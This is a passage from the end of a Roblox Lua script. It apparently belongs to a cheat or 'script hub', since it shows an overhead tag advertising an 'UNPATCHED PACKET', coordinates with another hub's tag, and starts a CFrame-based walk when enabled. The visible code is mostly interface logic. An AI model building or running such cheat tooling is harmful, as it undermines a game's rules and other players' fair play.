    bb.Adornee = head
    bb.Size = UDim2.new(8, 0, 1.4, 0)
    bb.StudsOffset = Vector3.new(0, 2.2, 0)
    bb.AlwaysOnTop = true
    bb.Enabled = not cleanHubRunning()
    bb.Parent = head
    currentTag = bb

    local txt = Instance.new("TextLabel")
    txt.Size = UDim2.new(1, 0, 1, 0)
    txt.BackgroundTransparency = 1
    txt.Text = "1# UNPATCHED PACKET /cleanhubb"
    txt.TextColor3 = C.accent
    txt.TextStrokeColor3 = Color3.fromRGB(0, 0, 0)
    txt.TextStrokeTransparency = 0.2
    txt.Font = Enum.Font.GothamBlack
    txt.TextScaled = true
    txt.ZIndex = 10
    txt.Parent = bb

    -- clean hub puts its tag on the head after respawn: react right away
    head.ChildAdded:Connect(function(c)
        if c.Name == "CleanHubBB" then refreshTag() end
    end)
    head.ChildRemoved:Connect(function(c)
        if c.Name == "CleanHubBB" then task.defer(refreshTag) end
    end)
end

if LocalPlayer.Character then
    task.spawn(addOverheadTag, LocalPlayer.Character)
end
LocalPlayer.CharacterAdded:Connect(function(char)
    task.spawn(addOverheadTag, char)
end)

-- clean hub can be run before or after this script, or closed later
task.spawn(function()
    while screenGui.Parent do
        refreshTag()
        task.wait(0.5)
    end
    if currentTag then currentTag:Destroy() end
end)

-- ================================================================
--                        INIT
-- ================================================================
applyMinimized()
paintWalk()
paintIdle()
paintStreamer()
refreshStreamerMasks()
if config.CFrameEnabled and lagging then startCFrameWalk() end

